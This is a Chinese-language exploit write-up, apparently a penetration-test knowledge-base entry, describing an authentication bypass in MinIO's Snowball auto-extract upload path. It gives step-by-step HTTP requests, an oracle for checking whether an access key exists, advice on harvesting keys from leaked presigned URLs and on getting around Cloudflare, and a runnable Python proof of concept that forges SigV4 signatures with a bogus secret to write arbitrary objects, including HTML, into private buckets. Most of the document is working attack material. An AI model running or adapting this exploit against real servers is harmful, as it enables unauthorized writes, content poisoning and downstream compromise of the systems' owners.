# MinIO Snowball auto-extract 免签写入（仅需 Access Key，无需 Secret）

## 结论

MinIO 的 Snowball auto-extract 处理分支对 `PUT /<bucket>/<key>.tar` 不校验 SigV4
签名。只要拿到一枚**真实存在的 Access Key ID**（Secret 不知道、随便填），并在请求里
带上 `X-Amz-Meta-Snowball-Auto-Extract: true`、请求体为**原始 tar**，即可向该 AK
有权写权限的桶里任意写对象（HTTP 200 + ETag）。

适用范围：目标 MinIO 的普通流式 PUT 已被修补（普通 `STREAMING-UNSIGNED-PAYLOAD-TRAILER`
+ aws-chunked 会回 `403 SignatureDoesNotMatch`），但 Snowball 分支漏了验签。
实测版本落在 `< RELEASE.2026-04-11T03-20-12Z` 区间（按目标版本号确认）。

## 前置条件

1. 目标是 MinIO S3 API（不是普通 Web）：
   - `GET /` 常见 `307` 跳 `http://<host>:9001`（控制台）
   - 响应头含 `x-amz-id-2` / `x-amz-request-id` / 可能 `x-ratelimit-limit`
   - Cloudflare 前置不影响打 S3 API
2. 已有 **Access Key ID**。常见来源（无需爆破）：
   - 匿名/未授权上传接口返回的 presigned URL，从 `X-Amz-Credential=<AK>/<date>/<region>/s3/aws4_request` 取出
   - 前端 JS / 配置 / 备份文件泄漏
3. 请求体必须是**原始 tar 字节**。用 `aws-chunked` 分帧会走另一条已验签的分支，必然 403。
4. 目标桶名可从 presigned URL、报错信息或目录猜测获得。

## 请求流程

### 0) 指纹

```http
GET / HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0
```

→ `307` + `location: http://<TARGET>:9001`，响应头 `x-amz-id-2`、`x-amz-request-id`。

### 1) AK 存在性 oracle（不需要 Secret）

```http
GET / HTTP/1.1
Host: <TARGET>
x-amz-date: <ISO8601 ts>
x-amz-content-sha256: <sha256(empty)>
Authorization: AWS4-HMAC-SHA256 Credential=<AK>/<date>/us-east-1/s3/aws4_request,
  SignedHeaders=host;x-amz-content-sha256;x-amz-date, Signature=<随机 secret 算出的签名>
```

判读（关键：同一个"乱签名"两种回包区分 AK 真伪）：

| 回包 | 含义 |
|---|---|
| `403 SignatureDoesNotMatch` | AK **存在**，只是 Secret 不对 —— 可利用 |
| `403 InvalidAccessKeyId`（`The Access Key Id you provided does not exist in our records.`） | AK 不存在/已轮换 |

### 2) 阴性对照（确认不是"整个 PUT 都不验签"）

普通流式 PUT，**不带** Snowball 头：

```http
PUT /<BUCKET>/probe.tar HTTP/1.1
Host: <TARGET>
x-amz-date: <ts>
x-amz-content-sha256: STREAMING-UNSIGNED-PAYLOAD-TRAILER
x-amz-decoded-content-length: <len>
Content-Encoding: aws-chunked
x-amz-trailer: x-amz-checksum-crc32
Authorization: AWS4-HMAC-SHA256 Credential=<AK>/..., Signature=<随机 secret>

<aws-chunked 分帧的 tar>
```

→ 应回 `403 SignatureDoesNotMatch`。若这里就 200，说明是更宽松的 CVE-2026-41145 流式绕过，
优先用那条（见 KB `minio-streaming-unsigned-payload-trailer-sigv4-bypass-cve-20`）。

### 3) 阳性：Snowball auto-extract 免签 PUT

```http
PUT /<BUCKET>/<probe>.tar HTTP/1.1
Host: <TARGET>
x-amz-date: <ts>
x-amz-content-sha256: STREAMING-UNSIGNED-PAYLOAD-TRAILER
X-Amz-Meta-Snowball-Auto-Extract: true
Content-Type: text/plain
Authorization: AWS4-HMAC-SHA256 Credential=<AK>/<date>/us-east-1/s3/aws4_request,
  SignedHeaders=host;x-amz-content-sha256;x-amz-date, Signature=<随机 secret 算出的错误签名>

<原始 tar 字节；tar 内文件名为 <probe>.txt 等>
```

成功判据：

```
HTTP/2 200
Content-Length: 0
Etag: "<md5>"
X-Amz-Request-Id: <id>
```

tar 内的文件按条目名直接落在 `<BUCKET>/` 根。`Content-Type` 不做白名单：
`text/html` 同样 200（可托管 HTML，若该桶被当静态站/回源使用则进一步利用）。

### 4) 读回 / 能力边界

```http
GET /<BUCKET>/<probe>.txt HTTP/1.1
Host: <TARGET>
```

- `403 AccessDenied` → 写成功但匿名不可读；用泄漏 AK + 随机 Secret 的签名 GET 同样过不了验签，
  即**只写不可读**。
- 跨桶：`PUT /minio/...` 常见 `403 AllAccessDisabled`；`PUT /koda/...`、`/public/...`、
  `/uploads/...` 等与随机不存在桶一样回 `403 AccessDenied` —— **不能用回包区分桶是否存在**。
- 无 Secret 就无法 DELETE / ListObjects / 读对象，收益止于"污染目标桶"。

## 可直接跑的 PoC（占位符已脱敏）

```python
import io, os, time, tarfile, hashlib, hmac, datetime, json
import requests

HOST   = "<TARGET>"            # 如 res.example.com（S3 API 入口）
BASE   = f"https://{HOST}"
AK     = "<REDACTED_AK>"       # 仅需 Access Key ID；Secret 未知
BUCKET = "<BUCKET>"            # 该 AK 有权写入的桶
REGION, SERVICE = "us-east-1", "s3"
UA = os.environ.get("ARTEX_UA", "artx-poc/1.0")

def sigv4(method, path, payload_hash, ts):
    stamp = ts[:8]
    hdrs = {"host": HOST, "x-amz-content-sha256": payload_hash, "x-amz-date": ts}
    sh = ";".join(sorted(hdrs))
    ch = "".join(f"{k}:{hdrs[k]}\n" for k in sorted(hdrs))
    cr = "\n".join([method, path, "", ch, sh, payload_hash])
    scope = f"{stamp}/{REGION}/{SERVICE}/aws4_request"
    sts = "\n".join(["AWS4-HMAC-SHA256", ts, scope,
                     hashlib.sha256(cr.encode()).hexdigest()])
    k = ("AWS4" + "randomsecret1234567890").encode()   # 故意用错 Secret
    for m in (stamp, REGION, SERVICE, "aws4_request"):
        k = hmac.new(k, m.encode(), hashlib.sha256).digest()
    return (f"AWS4-HMAC-SHA256 Credential={AK}/{scope}, "
            f"SignedHeaders={sh}, "
            f"Signature={hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()}")

t = int(time.time())
inner = f"artx-probe-{t}.txt"
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w") as tf:          # 原始 tar，非 aws-chunked
    info = tarfile.TarInfo(inner)
    data = b"probe\n"
    info.size, info.mtime = len(data), t
    tf.addfile(info, io.BytesIO(data))
raw = buf.getvalue()

ts  = datetime.datetime.now(datetime.timezone.utc).strftime("%Y%m%dT%H%M%SZ")
ph  = "STREAMING-UNSIGNED-PAYLOAD-TRAILER"
key = f"/{BUCKET}/artx-probe-{t}.tar"
r = requests.put(BASE + key, data=raw, timeout=30, headers={
    "User-Agent": UA,
    "x-amz-date": ts,
    "x-amz-content-sha256": ph,
    "X-Amz-Meta-Snowball-Auto-Extract": "true",
    "Content-Type": "text/plain",
    "Authorization": sigv4("PUT", key, ph, ts),
})
print("SNOWBALL PUT:", r.status_code, "inner:", inner,
      "etag:", r.headers.get("etag"), "rid:", r.headers.get("x-amz-request-id"))

time.sleep(3)
g = requests.get(f"{BASE}/{BUCKET}/{inner}", headers={"User-Agent": UA}, timeout=20)
print("ANON GET written object:", g.status_code, g.text[:160].replace("\n", " "))
# 200 = 可读（更严重）；403 AccessDenied = 只写不可读
```

## 判据汇总（快速表）

| 现象 | 结论 |
|---|---|
| PUT 200 + Etag + X-Amz-Request-Id | 免签写入成立 |
| PUT 403 `SignatureDoesNotMatch` 且带 Snowball 头 | 该版本已修 Snowball 分支 |
| PUT 400/403 提示 `InvalidRequest`/`IncompleteBody` | 请求体不是原始 tar（被 aws-chunked 包了） |
| PUT 403 `AccessDenied`（签名 OK 的对照下） | AK 对该桶无写权限，换桶名 |
| 匿名 GET 403 AccessDenied | 写成功但不可读 |
| 换桶 403 AccessDenied | 与不存在桶同码，无法判存在 |

## 常见失败原因

1. **用了 aws-chunked 分帧**：Snowball 分支要求裸 tar；分帧会落到验签分支。
2. **AK 已轮换**：oracle 回 `InvalidAccessKeyId`，说明该 AK 死了，别继续。
3. **Secret 拼错成"空"**：签名计算必须走完整 SigV4 流程（Secret 内容任意），
   头也必须是 `AWS4-HMAC-SHA256 Credential=...` 格式，裸 `Authorization: <AK>` 到不了 handler。
4. **桶名不对**：先试 presigned URL 里出现的桶；IAM 锁桶时其他桶全 `AccessDenied`。
5. **被 Cloudflare 拦**：若回 Cloudflare 页面而非 XML，说明 S3 API 没直连到源，换
   `:9000`/源站 IP 或找绕过 CDN 的解析。

## 影响与处置

- 影响：向私有桶任意写对象（可写 `text/html`），可污染静态资源/前端托管内容；
  若有下游读取该桶（CDN 回源、备份恢复、配置加载）可进一步利用。
- 本次实测因 IAM 锁死单桶且不可读，仅定级 medium。
- 善后：探针对象 `artx-*` 需桶主删除（无 Secret 无法自行 DELETE）。
